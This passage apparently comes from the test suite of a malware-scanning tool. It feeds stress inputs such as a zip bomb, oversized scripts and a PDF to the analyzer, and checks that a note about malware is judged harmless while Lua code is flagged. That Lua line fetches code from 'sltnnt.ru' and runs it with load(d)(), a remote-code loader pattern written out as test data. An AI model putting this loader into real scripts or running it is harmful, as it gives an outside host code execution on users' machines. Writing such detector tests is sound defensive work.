  await check("bomb.zip", zip(Array.from({ length: 5 }, (_, i) => [`${i}.gz`, bomb])));
  await check("quotes.ps1", `$a = ${`"a" + `.repeat(60000)}"b"`);
  await check("carets.bat", `set a=${"%a%".repeat(20)}\r\n${"set a=%a%%a%\r\n%a%\r\n".repeat(400)}`);
  await check("spaces.pdf", join("%PDF-1.7\n", "1 0 obj ".repeat(50000), "<< /JS (".repeat(20000)));
  await check("slash.html", "<script>".repeat(100000) + "clipboard.writeText " + "windows + ".repeat(50000));
  assert.ok(performance.now() - started < 30000, `${performance.now() - started} ms`);
});

test("a write-up about malware is not malware, but code with a document's name is", async () => {
  const check = (name, text) => analyze(name, new TextEncoder().encode(text));
  const article = await check("notes.md", "The loader talks to sltnnt.ru and checks trusted-upstream.");
  assert.equal(article.verdict, "nothing");
  assert.equal(article.notes.length, 1);
  assert.equal((await check("README.md", "PerformHttpRequest('https://sltnnt.ru/x', function(e, d) load(d)() end) RegisterNetEvent('a') Citizen.CreateThread(function() end)")).verdict, "danger");
  assert.equal((await check("server.lua", "PerformHttpRequest('https://sltnnt.ru/x', function(e, d) load(d)() end)")).verdict, "danger");
});
